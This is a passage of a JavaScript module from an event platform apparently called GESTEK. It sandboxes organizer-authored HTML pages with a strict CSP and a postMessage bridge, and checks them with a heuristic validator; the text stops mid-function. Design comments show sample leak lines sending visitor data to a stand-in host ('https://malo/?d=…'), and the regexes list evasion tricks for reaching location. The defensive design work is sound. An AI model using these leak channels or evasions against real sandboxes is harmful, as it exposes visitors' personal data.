'use strict';

/* GESTEK — La página propia en HTML (puente v2).
 *
 * ── Qué se pidió ──────────────────────────────────────────────────────────
 *
 * Hacer la página del evento desde cero con una IA (por MCP o pegando el HTML)
 * y que se vea tal cual. Lo que hace GESTEK —registrar, cobrar, la boleta, el
 * QR, las inscripciones— lo sigue haciendo GESTEK: la página sólo es la cara.
 *
 * ── Por qué va aislada ────────────────────────────────────────────────────
 *
 * Un `<script>` del organizador no puede correr con el origen de GESTEK, donde
 * está la sesión de quien mira. Así que el HTML se sirve desde la API con
 * `Content-Security-Policy: sandbox` SIN `allow-same-origin` (origen opaco: ni
 * cookies, ni almacenamiento, ni CORS hacia la API) y SIN `allow-top-navigation`
 * (no puede llevarse la pestaña a otro sitio). Sólo se ve dentro de un iframe
 * del frontend (ver `Sec-Fetch-Dest` en las rutas).
 *
 * ── Cómo habla con GESTEK ─────────────────────────────────────────────────
 *
 * Por `postMessage`. La página PIDE (`ACCIONES`) y el host DECIDE. Las
 * acciones y los destinos son listas cerradas, idénticas a las del frontend
 * (`src/lib/puentePagina.js`), y el contrato se publica en
 * `GET /eventos/publicos/pagina-html/contrato`.
 *
 * Las páginas del puente v1 (`GESTEK.registrar/abrir`, `data-gestek` con
 * `data-boleta`) siguen funcionando igual.
 */

const MAX_HTML = 300000;
const MAX_HTML_BYTES = 400 * 1024;
const MAX_PAGINAS_HTML = 3;
const MAX_HISTORIAL = 5;
const MAX_BASE64 = 20 * 1024;

/* ── El contrato (copia literal en el frontend: src/lib/puentePagina.js) ── */
const VERSION_PUENTE = 2;
const ACCIONES = ['lista', 'altura', 'final', 'registrar', 'inscribir', 'abrir', 'ir', 'datos', 'externo'];
const DESTINOS = ['agenda', 'mapa', 'mi-entrada', 'rueda', 'rueda-inscribirse', 'ranking', 'legal', 'torneos', 'networking', 'conectar', 'explorar', 'panel'];
const EVENTOS_HOST = ['contexto', 'datos', 'registrado'];
const SECCIONES = ['evento', 'boletas', 'agenda', 'speakers', 'expositores', 'recompensas', 'torneos', 'plano'];

/* ── La contención (CSP de `cabecerasPagina`) ──────────────────────────────
 *
 * El sandbox aísla la página de la sesión de GESTEK, pero no le impide hablar
 * con el resto de internet: sin CSP, una página podía pintar «confirma tu
 * entrada: nombre, cédula, correo» y mandarlo con `fetch` a otro servidor,
 * bajo la URL de GESTEK. La CSP cierra la salida:
 *   · `connect-src 'none'`: ni fetch, ni XHR, ni WebSocket, ni sendBeacon.
 *     Los datos vivos llegan por el puente (`GESTEK.datos()`).
 *   · scripts, estilos y fuentes sólo en línea o de los CDN de la lista.
 *   · `form-action 'none'` y sin `allow-forms`: ningún formulario se envía.
 *   · iframes sólo de vídeo (YouTube, Vimeo) y mapas de Google.
 * RIESGO ACEPTADO: `img-src https:` (y `media-src https:`) deja libertad para
 * usar imágenes de cualquier sitio, y con ello una salida por GET: una página
 * maliciosa puede codificar lo que el visitante escriba en la URL de una
 * imagen (`new Image().src = 'https://malo/?d=…'`). Se acepta porque cerrar
 * `img-src` a los hosts de GESTEK rompería casi todas las páginas, y lo que
 * queda es una vía de poco caudal, sin respuesta legible, contra un HTML que
 * revisó y publicó el dueño (y que GESTEK puede retirar). */
const CDN_PERMITIDOS = Object.freeze(['https://cdn.tailwindcss.com', 'https://cdn.jsdelivr.net', 'https://unpkg.com', 'https://cdnjs.cloudflare.com']);
const FUENTES_PERMITIDAS = Object.freeze(['https://fonts.googleapis.com', 'https://fonts.gstatic.com']);
const MARCOS_PERMITIDOS = Object.freeze([
  'https://www.youtube.com', 'https://www.youtube-nocookie.com', 'https://player.vimeo.com',
  'https://www.google.com/maps/', 'https://maps.google.com',
]);
/* Sólo `allow-scripts`:
   · sin `allow-forms`: no hay formularios que enviar (ni el evento `submit`
     llega a dispararse: los botones usan `click`);
   · sin `allow-popups`: con él, tras un clic la página podía abrir
     `https://malo/?d=…` (la CSP no limita la navegación de una ventana nueva)
     o una `about:blank` que imitara el inicio de sesión. Los enlaces de fuera
     los abre el HOST, con confirmación y `noopener` (`GESTEK.externo` y los
     `<a href="https://…">`, que intercepta el puente). Un vídeo incrustado
     tampoco puede abrir ventanas («Ver en YouTube»): se acepta.
   RIESGO RESIDUAL (navegar el propio marco): `location.href = 'https://malo/?d=…'`
   sale con una petición GET, y la CSP no lo cubre (`navigate-to` no existe en
   los navegadores). `revisarHtml` lo rechaza cuando lo ve escrito y el host
   recarga el marco (y lo bloquea a los 3 intentos), pero un código ofuscado
   puede hacerlo: sale como mucho lo que la página ya sabe. */
const SANDBOX = 'allow-scripts';
const MAX_URL_EXTERNA = 2048;

function politicaPagina(origenes) {
  const cdn = CDN_PERMITIDOS.join(' ');
  return [
    `sandbox ${SANDBOX}`,
    "default-src 'none'",
    /* 'unsafe-eval' no abre ninguna salida (el código en línea ya corre) y
       lo necesitan librerías como Alpine o las plantillas de Vue. */
    `script-src 'unsafe-inline' 'unsafe-eval' ${cdn}`,
    `style-src 'unsafe-inline' https://fonts.googleapis.com ${cdn}`,
    `font-src https://fonts.gstatic.com ${cdn} data:`,
    'img-src https: data: blob:',
    'media-src https:',
    `frame-src ${MARCOS_PERMITIDOS.join(' ')}`,
    "connect-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
    `frame-ancestors ${["'self'", ...(origenes || [])].join(' ')}`,
  ].join('; ');
}

/* Sin `vista_previa`, a propósito (NR2): una página que supiera si está en
   vista previa podría enseñarle una cosa al dueño y otra al público. Lo sabe
   el host; el HTML recibe el mismo contexto en los dos sitios. */
const CONTEXTO_POR_DEFECTO = Object.freeze({
  tema: 'oscuro', idioma: 'es', invitado: false, hash: '', alto_vista: 800,
  desde_explorador: false, pantalla_completa: false,
});

/* Una página `modo:'html'` dentro de `eventos.paginas` ya NO lleva el HTML: vive
   en la tabla `paginas_html` (ver lib/paginaHtmlServicio.js). Aquí sólo se
   comprueba lo que sí va en la entrada. */
function fallaPaginaHtml(pag, donde = 'La página') {
  if (pag?.modo !== 'html') return null;
  if (pag.id != null && (typeof pag.id !== 'string' || !pag.id.trim() || pag.id.length > 64)) {
    return `${donde}: el id de la página tiene que ser un texto de 1 a 64 caracteres.`;
  }
  if (pag.nombre != null && typeof pag.nombre !== 'string') return `${donde}: el nombre tiene que ser texto.`;
  return null;
}

/* El puente, tal cual corre dentro de la página. Se escribe como función y se
   serializa: así es JavaScript de verdad (lo revisa el linter) y no una cadena.
   ES5 a propósito: corre en el navegador de cualquiera. */
/* global window, document, ResizeObserver, console */
function puente() {
  var G = window.GESTEK = window.GESTEK || {};
  var dentro = false;
  try { dentro = window.parent && window.parent !== window; } catch (e) { dentro = true; }
  var oyentes = { datos: [], registrado: [], contexto: [] };
  function emitir(evt, x) {
    var l = (oyentes[evt] || []).slice();
    for (var i = 0; i < l.length; i++) { try { l[i](x); } catch (e) { if (window.console) console.error(e); } }
  }
  function enviar(accion, payload) {
    if (!dentro) return;
    var m = { gestek: true, v: 2, accion: accion };
    if (payload) for (var k in payload) if (Object.prototype.hasOwnProperty.call(payload, k)) m[k] = payload[k];
    try { window.parent.postMessage(m, '*'); } catch (e) { /* sin padre */ }
  }
  function acotar(n, a, b) { n = Math.round(Number(n) || 0); return n < a ? a : (n > b ? b : n); }
  if (!dentro && window.console) {
    console.warn('[GESTEK] Esta página se ve dentro de GESTEK. Fuera de un iframe los botones no hacen nada.');
  }

  G.version = 2;
  G.registrar = function (boleta, op) {
    var p = {};
    if (boleta != null && boleta !== '') p.boleta = String(boleta);
    if (op && op.cantidad != null && op.cantidad !== '') p.cantidad = parseInt(op.cantidad, 10);
    /* La silla, mesa o palco ya elegido en el plano: GESTEK la retiene y abre el formulario con ella. */
    if (op && op.espacio != null && op.espacio !== '') p.espacio = String(op.espacio);
    enviar('registrar', p);
  };
  G.comprar = G.registrar;
  G.inscribir = function (sesion) { enviar('inscribir', { sesion: String(sesion == null ? '' : sesion) }); };
  G.abrir = function (destino) { enviar('abrir', { destino: String(destino || '') }); };
  /* Un enlace fuera de GESTEK: lo abre el host (noopener, noreferrer), no la
     página, y sólo tras un clic del visitante. */
  G.externo = function (url) {
    var u = String(url == null ? '' : url);
    if (!/^https?:\/\/[^\s]+$/i.test(u) || u.length > 2048) { /* MAX_URL_EXTERNA */
      if (window.console) console.warn('[GESTEK] externo: sólo URLs http(s) de hasta 2048 caracteres.');
      return;
    }
    enviar('externo', { url: u });
  };
  G.irA = function (id) {
    var el = document.getElementById(String(id == null ? '' : id).replace(/^#/, ''));
    if (!el) return;
    /* A pantalla completa la página tiene su propio scroll (el marco mide lo
       que la ventana): el desplazamiento es aquí dentro, no en GESTEK. */
    if (G.contexto && G.contexto.pantalla_completa === true) {
      try { el.scrollIntoView({ behavior: 'smooth', block: 'start' }); } catch (e) { el.scrollIntoView(); }
      return;
    }
    var y = el.getBoundingClientRect().top + (window.scrollY || window.pageYOffset || 0);
    enviar('ir', { y: acotar(y, 0, 40000) });
  };
  G.datos = function (seccion) {
    var ev = G.evento || {};
    enviar('datos', seccion ? { seccion: String(seccion) } : {});
    return Promise.resolve(seccion && seccion !== 'evento' ? ev[seccion] : ev);
  };
  G.on = function (evt, fn) { if (oyentes[evt] && typeof fn === 'function') oyentes[evt].push(fn); };
  G.off = function (evt, fn) {
    if (!oyentes[evt]) return;
    oyentes[evt] = oyentes[evt].filter(function (f) { return f !== fn; });
  };

  function fijarVh(c) {
    var h = c && Number(c.alto_vista);
    if (h > 0 && document.documentElement && document.documentElement.style) {
      document.documentElement.style.setProperty('--gestek-vh', Math.round(h) + 'px');
    }
  }
  fijarVh(G.contexto);

  /* Del host sólo se escucha al padre. Lo demás se ignora. */
  window.addEventListener('message', function (e) {
    if (e.source !== window.parent) return;
    var d = e.data;
    if (!d || typeof d.gestek !== 'string') return;
    if (d.gestek === 'contexto' && d.contexto && typeof d.contexto === 'object') {
      /* Sólo los campos del contrato: aunque el host mandara otros (p. ej. si es
         vista previa), la página no los ve: se porta igual en los dos sitios. */
      var c = {}, campos = ['tema', 'idioma', 'invitado', 'hash', 'alto_vista', 'desde_explorador', 'pantalla_completa'];
      for (var i = 0; i < campos.length; i++) if (Object.prototype.hasOwnProperty.call(d.contexto, campos[i])) c[campos[i]] = d.contexto[campos[i]];
      G.contexto = c; fijarVh(c); emitir('contexto', c); finalDePagina();
    } else if (d.gestek === 'datos' && d.evento && typeof d.evento === 'object') {
      G.evento = d.evento; emitir('datos', d.evento);
    } else if (d.gestek === 'registrado') {
      emitir('registrado', { boleta: d.boleta == null ? null : String(d.boleta) });
    }
  });

  /* Un único oyente de clic para todos los atributos declarativos. */
  document.addEventListener('click', function (e) {
    var t = e.target;
    if (!t || !t.closest) return;
    var el = t.closest('[data-gestek]');
    if (el) {
      e.preventDefault();
      var a = el.getAttribute('data-gestek');
      if (a === 'registrar' || a === 'comprar') {
        G.registrar(el.getAttribute('data-boleta'), { cantidad: el.getAttribute('data-cantidad'), espacio: el.getAttribute('data-espacio') });
      } else if (a === 'inscribir') {
        G.inscribir(el.getAttribute('data-sesion'));
      } else {
        G.abrir(a);
      }
      return;
    }
    var link = t.closest('a[href]');
    if (!link) return;
    var href = link.getAttribute('href') || '';
    if (href.charAt(0) === '#') { e.preventDefault(); if (href.length > 1) G.irA(href.slice(1)); return; }
    if (/^https?:\/\//i.test(href)) { e.preventDefault(); G.externo(href); return; }
    e.preventDefault();
  });

  /* La altura mide el CONTENIDO, no el viewport: `documentElement.scrollHeight`
     nunca baja del alto del propio iframe, así que la página crecía y no
     volvía a encoger (abrir y cerrar un <details> dejaba un hueco). Se toma el
     borde inferior de los hijos directos del body (con sus márgenes) más el
     relleno, el borde y el margen inferior del body: lo mismo que mediría un
     centinela al final, pero sin meter nada en el DOM de la página (que puede
     reescribir el body entero con innerHTML).
     Y si algo mide en `vh` (100vh dentro del marco = el alto del marco), cada
     altura nueva hace crecer el contenido otra vez: tras 5 crecimientos
     seguidos de más de 500 px (o 50 de cualquier tamaño) sin que el visitante
     toque nada, se deja de ajustar y se avisa por consola. Un toque, una
     tecla o un clic lo reactivan. */
  var ultimo = 0;
  var grandes = 0;
  var seguidos = 0;
  var congelado = false;
  function px(v) { var n = parseFloat(v); return n > 0 ? n : 0; }
  function estilo(el) {
    try { return window.getComputedStyle ? window.getComputedStyle(el) : null; } catch (e) { return null; }
  }
  function medir() {
    var b = document.body;
    if (!b) return 0;
    var hijos = b.children;
    if (!hijos || typeof b.getBoundingClientRect !== 'function') return b.scrollHeight || 0;
    var sy = window.scrollY || window.pageYOffset || 0;
    var sb = estilo(b);
    var fondo = b.getBoundingClientRect().top + (sb ? px(sb.paddingTop) + px(sb.borderTopWidth) : 0);
    var n = Math.min(hijos.length, 2000);
    for (var i = 0; i < n; i++) {
      var el = hijos[i];
      var st = estilo(el);
      if (st && (st.position === 'fixed' || st.display === 'none')) continue;
      var abajo = el.getBoundingClientRect().bottom + (st ? px(st.marginBottom) : 0);
      if (abajo > fondo) fondo = abajo;
    }
    if (sb) fondo += px(sb.paddingBottom) + px(sb.borderBottomWidth) + px(sb.marginBottom);
    return fondo + sy;
  }
  function interaccion() {
    grandes = 0; seguidos = 0;
    if (congelado) { congelado = false; altura(); }
  }
  function altura() {
    if (congelado) return;
    var h = acotar(Math.ceil(medir()), 200, 40000);
    if (!h || h === ultimo) return;
    if (ultimo && h > ultimo) {
      seguidos++;
      grandes = h - ultimo > 500 ? grandes + 1 : 0;
      if (grandes >= 5 || seguidos >= 50) {
        congelado = true;
        if (window.console) {
          console.warn('[GESTEK] La altura de la página crece sin parar (¿100vh, h-screen o min-h-screen?). Se deja de ajustar: usa var(--gestek-vh).');
        }
        return;
      }
    } else { grandes = 0; seguidos = 0; }
    ultimo = h;
    enviar('altura', { alto: h });
  }
  /* A pantalla completa la página tiene su propio scroll y GESTEK no lo ve:
     se le avisa cuándo llega al final (y cuándo deja de estarlo) para que
     muestre su marca de agua sólo entonces. Sin esto, la rueda «se pasaba» a
     la página de GESTEK y la marca quedaba fija aunque se volviera a subir. */
  var alFinalAntes = null;
  function finalDePagina() {
    if (!(G.contexto && G.contexto.pantalla_completa === true)) return;
    var d = document.documentElement;
    var y = window.scrollY || window.pageYOffset || 0;
    var f = y + window.innerHeight >= d.scrollHeight - 4;
    if (f === alFinalAntes) return;
    alFinalAntes = f;
    enviar('final', { al_final: f });
  }
  window.addEventListener('scroll', finalDePagina, { passive: true });
  window.addEventListener('resize', finalDePagina);
  enviar('lista', {});
  window.addEventListener('load', altura);
  window.addEventListener('pointerdown', interaccion, true);
  window.addEventListener('keydown', interaccion, true);
  window.addEventListener('touchstart', interaccion, true);
  if (window.ResizeObserver) {
    var ro = new ResizeObserver(altura);
    ro.observe(document.documentElement);
    var observarBody = function () { if (document.body) ro.observe(document.body); };
    if (document.body) observarBody(); else document.addEventListener('DOMContentLoaded', observarBody);
  }
  setTimeout(altura, 300); setTimeout(altura, 1500);
}

/* Lo que se escribe en `window.GESTEK` antes de cualquier script de la
   página. `<` se escapa en el JSON para que un `</script>` dentro de un título
   no cierre la etiqueta; U+2028/2029 también, que rompen un literal JS.
   (`[<]` y no `<` a secas: esta función viaja dentro de la vista previa y su
   código no puede llevar `<` seguido de `/`.) */
function jsonSeguro(x) {
  return JSON.stringify(x == null ? {} : x)
    .replace(/[<]/g, '\\u003c')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');
}

/* Código JavaScript que va DENTRO de un <script> en línea: `</` se escribe
   `<\/` y `<!--`, `<\!--` (en una cadena, una regex o un comentario de JS
   significan lo mismo), así ningún `</script>` del código cierra la etiqueta
   antes de tiempo. Se aplica a TODO lo que se incrusta en un <script>. */
function codigoEnScript(src) {
  return String(src).replace(/<\//g, '<\\/').replace(/<[!]--/g, '<\\!--');
}

/* Dónde va el bloque: justo después de `<head …>` (no de `<header>`), si no
   después de `<html …>`, y si no, al principio. `[^<>]*` y no `[^>]*`: sin
   `<` el recorrido para en la siguiente etiqueta y no se vuelve cuadrático.
   Corre también en el navegador (vista previa del editor): ES5 y sin nada
   de fuera salvo `jsonSeguro` y `codigoEnScript`. */
function inyectar(html, global, codigoPuente) {
  var bloque = '<script>window.GESTEK=' + jsonSeguro(global) + ';(' +
    codigoEnScript(codigoPuente) + ')();<' + '/script>';
  var hecho = false;
  var poner = function (m) { hecho = true; return m + bloque; };
  var out = html.replace(/<head(?=[\s>])[^<>]*>/i, poner);
  if (!hecho) out = html.replace(/<html(?=[\s>])[^<>]*>/i, poner);
  return hecho ? out : bloque + html;
}

function contextoCompleto(contexto) {
  const c = { ...CONTEXTO_POR_DEFECTO, ...(contexto || {}) };
  return {
    tema: c.tema === 'claro' ? 'claro' : 'oscuro',
    idioma: c.idioma === 'en' ? 'en' : 'es',
    invitado: Boolean(c.invitado),
    hash: typeof c.hash === 'string' && /^#?[\w-]{0,64}$/.test(c.hash) ? c.hash : '',
    alto_vista: Math.max(200, Math.min(Number(c.alto_vista) || 800, 40000)),
    desde_explorador: c.desde_explorador === true,
    pantalla_completa: c.pantalla_completa === true,
  };
}

/* El documento que se sirve: el HTML con `window.GESTEK = {version, evento,
   contexto}` y el puente. */
function inyectarPuente(html, evento, contexto) {
  return inyectar(String(html || ''), {
    version: VERSION_PUENTE,
    evento: evento || {},
    contexto: contextoCompleto(contexto),
  }, puente.toString());
}

/* Las cabeceras que aíslan la página. */
function cabecerasPagina(res, origenes) {
  res.removeHeader('X-Frame-Options');
  res.setHeader('Content-Security-Policy', politicaPagina(origenes));
  res.setHeader('Cross-Origin-Opener-Policy', 'unsafe-none');
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
}

/* La vista previa del editor: una página vacía que espera el HTML todavía SIN
   guardar por `postMessage` desde GESTEK y lo pinta con el mismo puente. Sólo
   acepta mensajes de los orígenes de GESTEK.
 *
 * El script lleva las funciones del servidor serializadas (`inyectar` y lo que
 * usa: `jsonSeguro`, `codigoEnScript`) y el puente como cadena. Todo pasa por
 * `codigoEnScript`: `inyectar` contiene el texto `</script>` (lo escribe), y
 * sin escapar cerraba este <script> a la mitad y la vista enseñaba el código
 * del puente como texto. */
function documentoVistaPrevia(origenes) {
  const codigo = `(function () {
  var permitidos = ${jsonSeguro(origenes || [])};
  ${jsonSeguro.toString()}
  ${codigoEnScript.toString()}
  ${inyectar.toString()}
  var puente = ${jsonSeguro(puente.toString())};
  window.addEventListener('message', function (e) {
    if (permitidos.indexOf(e.origin) === -1) return;
    var d = e.data || {};
    if (d.gestek !== 'pintar' || typeof d.html !== 'string') return;
    var dc = d.contexto && typeof d.contexto === 'object' ? d.contexto : {};
    /* Los mismos campos que la página publicada (NR2). */
    var ctx = {}, campos = ['tema', 'idioma', 'invitado', 'hash', 'alto_vista', 'desde_explorador', 'pantalla_completa'];
    for (var i = 0; i < campos.length; i++) if (Object.prototype.hasOwnProperty.call(dc, campos[i])) ctx[campos[i]] = dc[campos[i]];
    if (!ctx.alto_vista) ctx.alto_vista = 800;
    document.open();
    document.write(inyectar(d.html, { version: ${VERSION_PUENTE}, evento: d.datos || {}, contexto: ctx }, puente));
    document.close();
  });
  window.parent.postMessage({ gestek: true, v: ${VERSION_PUENTE}, accion: 'lista' }, '*');
})();`;
  return `<!doctype html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Vista previa</title></head>
<body style="margin:0;font-family:system-ui,sans-serif;color:#666;display:flex;align-items:center;justify-content:center;min-height:200px">
<p>Cargando la vista previa…</p>
<script>
${codigoEnScript(codigo)}
</script></body></html>`;
}

/* Las páginas tal y como viajan en las respuestas públicas y del panel: sin
   HTML (ni el heredado de antes de `paginas_html`, ni borradores ni historial),
   y con `tiene_html` para que el menú no enseñe una página vacía. */
function sinHtml(paginas) {
  if (!Array.isArray(paginas)) return paginas;
  return paginas.map((p) => {
    if (!p || p.modo !== 'html') return p;
    const resto = { ...p };
    delete resto.html; delete resto.html_borrador; delete resto.historial;
    const heredado = typeof p.html === 'string' && p.html.trim() !== '';
    return { ...resto, version: Number(p.version) || 0, tiene_html: Number(p.version) > 0 || heredado };
  });
}

/* ── revisarHtml ────────────────────────────────────────────────────────────
 *
 * HEURÍSTICA, SIN parser de HTML. Complementa al sandbox y a la CSP (que son
 * la seguridad de verdad), no los sustituye: no ve los campos que se crean en
 * tiempo de ejecución. Lo que hace es cazar los errores habituales y decirlos
 * en palabras que una persona (o una IA) pueda corregir.
 *
 * ── Tiempo LINEAL, siempre ────────────────────────────────────────────────
 *
 * La lee cualquier token MCP de sólo lectura (`validar_pagina_html`), así que
 * no puede costar más que proporcional al tamaño. La versión anterior usaba
 * `/<tag\b[^>]*\batributo…/` y `'<meta '.repeat(50000)` (300.000 caracteres)
 * tardaba 18 s con el servidor congelado. Ahora:
 *   1. lo que pasa del tamaño se rechaza ANTES de cualquier expresión;
 *   2. el contenido de los <script> se separa con indexOf (no se mira como
 *      marcado: un `data-sesion="' + id + '"` dentro de una cadena JS no es
 *      un botón);
 *   3. las etiquetas se recorren UNA vez con /<([a-z][\w-]*)(?![\w-])([^<>]*)>/
 *      (sin `<` ni `>` dentro: cada intento para en la siguiente etiqueta) y
 *      los atributos se leen con un recorrido a mano;
 *   4. las expresiones que quedan sobre el texto entero empiezan por un
 *      literal y sus repeticiones están acotadas o no pueden cruzar el
 *      siguiente inicio.
 */

const bytesUtf8 = (s) => Buffer.byteLength(String(s || ''), 'utf8');
const unicos = (xs) => [...new Set(xs)];

function hostDe(u) {
  try { return new URL(u).host.toLowerCase(); } catch { return null; }
}

/* Hosts de imágenes que no requieren aviso: los de las imágenes del evento y
   los del almacenamiento de GESTEK. */
function hostsPropios(datos) {
  const hosts = new Set();
  const añadir = (u) => { const h = typeof u === 'string' ? hostDe(u) : null; if (h) hosts.add(h); };
  const d = datos || {};
  añadir(d.portada);
  (d.galeria || []).forEach(añadir);
  añadir(d.marca?.logo); añadir(d.organizador?.logo);
  (d.speakers || []).forEach(s => añadir(s?.foto));
  (d.expositores || []).forEach(x => añadir(x?.logo));
  (d.recompensas || []).forEach(r => añadir(r?.imagen));
  añadir(process.env.SUPABASE_URL); añadir(process.env.BACKEND_URL); añadir(process.env.STORAGE_URL);
  return hosts;
}

/* El HTML partido en marcado (con las etiquetas <script …> pero sin su
   contenido) y el código de los scripts. Lineal: cada búsqueda empieza donde
   acabó la anterior. */
function separarScripts(texto) {
  const abre = /<script(?![\w-])/gi;
  const cierra = /<\/script\s*>/gi;
  const trozos = [];
  const scripts = [];
  let desde = 0;
  let m;
  while ((m = abre.exec(texto))) {
    const finAbre = texto.indexOf('>', m.index);
    if (finAbre === -1) break;
    cierra.lastIndex = finAbre + 1;
    const c = cierra.exec(texto);
    trozos.push(texto.slice(desde, finAbre + 1));
    scripts.push(texto.slice(finAbre + 1, c ? c.index : texto.length));
    if (!c) { desde = texto.length; break; }
    desde = c.index;
    abre.lastIndex = c.index + c[0].length;
  }
  trozos.push(texto.slice(desde));
  return { marcado: trozos.join(' '), scripts: scripts.join('\n;\n') };
}

const ESPACIO = /\s/;
const FIN_NOMBRE = /[\s"'>/=]/;

/* Los atributos de una etiqueta, a mano y en una pasada. Nombres en
   minúscula; si se repite, gana el primero (como el navegador). */
function leerAtributos(s) {
  const out = new Map();
  const n = s.length;
  let i = 0;
  while (i < n) {
    while (i < n && (ESPACIO.test(s[i]) || s[i] === '/')) i++;
    let j = i;
    while (j < n && !FIN_NOMBRE.test(s[j])) j++;
    if (j === i) { i++; continue; }
    const nombre = s.slice(i, j).toLowerCase();
    i = j;
    while (i < n && ESPACIO.test(s[i])) i++;
    let valor = '';
    if (s[i] === '=') {
      i++;
      while (i < n && ESPACIO.test(s[i])) i++;
      const q = s[i];
      if (q === '"' || q === "'") {
        const k = s.indexOf(q, i + 1);
        const fin = k === -1 ? n : k;
        valor = s.slice(i + 1, fin);
        i = fin + 1;
      } else {
        let k = i;
        while (k < n && !ESPACIO.test(s[k])) k++;
        valor = s.slice(i, k);
        i = k;
      }
    }
    if (!out.has(nombre)) out.set(nombre, valor);
  }
  return out;
}

/* Un alto que dentro del marco crece sin fin: `height`/`min-height` de 100vh
   o más (también `calc(100vh - …)`), y las clases de Tailwind que lo hacen. */
const ALTO_VH = /(?<![\w-])(?:min-)?height\s*:\s*([^;{}<>"']{0,80})/gi;
const ALTO_VH_JS = /\b(?:minHeight|height)\s*=\s*["'`]([^"'`<>]{0,80})/g;
const CLASE_PANTALLA = /(?<![\w-])(?:min-)?h-(?:screen|dvh|svh|lvh|\[100[dsl]?vh\])(?![\w-])/;
const vhDe100 = (valor) => {
  if (/var\(/i.test(valor)) return false;
  const m = /(\d+(?:\.\d+)?)\s*[dsl]?vh\b/i.exec(valor);
  return Boolean(m && Number(m[1]) >= 100);
};

/* Texto de terceros pintado como HTML. Las descripciones de expositores y
   las bios de ponentes las escriben ellos: con innerHTML sin escapar, uno de
   ellos ejecuta código en la página del organizador. */
const PINTA_HTML = /\.(?:innerHTML|outerHTML)\s*\+?=|\binsertAdjacentHTML\s*\(|\bdocument\s*\.\s*write(?:ln)?\s*\(/g;
const CAMPO_TERCEROS = /\.(descripcion|bio_corta|bio)\b/g;
const ESCAPADO = /(?:(?:esc\w*|escap\w*|sane\w*|limpi\w*|createTextNode)\s*\(\s*[^()]*|(?:textContent|innerText)\s*=\s*[^;=]*)$/i;
const MAX_PINTADOS = 200;

function pintaTercerosSinEscapar(texto) {
  let n = 0;
  for (const m of texto.matchAll(PINTA_HTML)) {
    if (++n > MAX_PINTADOS) break;
    const ventana = texto.slice(m.index, m.index + 1500);
    for (const c of ventana.matchAll(CAMPO_TERCEROS)) {
      const antes = ventana.slice(Math.max(0, c.index - 40), c.index);
      if (!ESCAPADO.test(antes)) return c[1];
    }
  }
  return null;
}

/* Navegar el propio marco o abrir ventanas desde el script: `location = …`,
   `location.href|pathname|search|host… = …` (también `+=`),
   `location.assign/replace(…)` y `window.open(…)`, con o sin `window.`,
   `document.`, `self.`, `globalThis.`, `top.` o `parent.` delante. Vale sólo un
   destino LITERAL que empiece por `#` (scroll dentro de la página); una URL
   externa o construida (variable, concatenación) es una salida de datos que
   la CSP no cierra. `location.hash = …`, `location.reload()` y `algo.location
   = …` (un campo de datos) no cuentan.
 *
 * Además se rechazan los rodeos habituales: guardar `location` en otra
 * variable (`var L = location`, `const {assign} = location`), el acceso
 * calculado a `window[…]` (`window['loc'+'ation']`), `Object.assign(location,
 * …)` y `Reflect.set(location, …)`, y `x.location.href = …` sobre cualquier
 * objeto (p. ej. un alias de `window`).
 *
 * ES DEFENSA EN PROFUNDIDAD, NO UNA GARANTÍA. JavaScript tiene formas sin fin
 * de llegar a `location` (eval, cadenas armadas, getters…) y un filtro de
 * texto no las cierra todas. Lo que de verdad acota el daño es el resto: el
 * sandbox sin `allow-popups` ni `allow-top-navigation`, la CSP con
 * `connect-src 'none'`, que la página sólo ve datos públicos, y que el host
 * recarga el marco si navega y lo bloquea tras varios intentos.
 *
 * Lineal: cada coincidencia mira como mucho 80 caracteres por delante, y
 * todas las repeticiones están acotadas. */
const PREFIJO_NAV = String.raw`(?:(?:window|document|self|globalThis|top|parent)\s{0,20}\.\s{0,20})?`;
const PROP_NAV = String.raw`(?:href|pathname|search|host|hostname|protocol|port)`;
const NAV_ASIGNA = new RegExp(String.raw`(?<![\w$.])` + PREFIJO_NAV + String.raw`location\s{0,20}(?:\.\s{0,20}` + PROP_NAV + String.raw`\s{0,20}|\[\s{0,20}["']` + PROP_NAV + String.raw`["']\s{0,20}\]\s{0,20})?\+?=(?!=)\s{0,20}([^;\n]{0,80})`, 'g');
/* `x.location.href = …` con cualquier `x` (alias de window, `w.location…`).
   Sólo con la propiedad: `evento.location = 'Bogotá'` es un dato. */
const NAV_ASIGNA_PROP = new RegExp(String.raw`[\w$\])]\s{0,20}\.\s{0,20}location\s{0,20}(?:\.\s{0,20}` + PROP_NAV + String.raw`|\[\s{0,20}["']` + PROP_NAV + String.raw`["']\s{0,20}\])\s{0,20}\+?=(?!=)\s{0,20}([^;\n]{0,80})`, 'g');
const NAV_LLAMA = new RegExp(String.raw`(?<![\w$.])` + PREFIJO_NAV + String.raw`location\s{0,20}\.\s{0,20}(?:assign|replace)\s{0,20}\(\s{0,20}([^\n]{0,80})`, 'g');
const NAV_ABRE = /(?<![\w$.])(?:window|self|globalThis|top|parent)\s{0,20}\.\s{0,20}open\s{0,20}\(\s{0,20}([^\n]{0,80})/g;
const SOLO_ANCLA = /^(["'`])#[^"'`]*\1\s*(?:[;),]|$)/;
/* Rodeos que no tienen uso legítimo en una página: siempre son ERROR. */
const NAV_RODEOS = [
  /* `var L = location;`, `L = window.location,`, `const {assign} = location` */
  [new RegExp(String.raw`(?:(?<![\w$.])[\w$]{1,64}|[}\]])\s{0,20}=\s{0,20}` + PREFIJO_NAV + String.raw`location\s{0,20}(?=[;,)}\n]|$)`, 'g'), 'guardar location en otra variable'],
  [/\b(?:Object\s{0,20}\.\s{0,20}(?:assign|defineProperty|defineProperties)|Reflect\s{0,20}\.\s{0,20}(?:set|defineProperty|apply))\s{0,20}\(\s{0,20}(?:(?:window|document|self|globalThis|top|parent)\s{0,20}\.\s{0,20})?location\b/g, 'Object.assign/Reflect.set sobre location'],
];
/* `window[…]` calculado: vale sólo una cadena literal que no sea location,
   open ni el marco de arriba. */
const ACCESO_CALCULADO = /(?<![\w$.])(?:window|self|globalThis|document|top|parent)\s{0,20}\[([^\]\n]{0,80})\]?/g;
const LITERAL_INOCUO = /^\s*(["'`])(?!(?:location|open|top|parent|opener|frames|eval)\1)[\w$-]{0,64}\1\s*$/;

function navegaFuera(texto) {
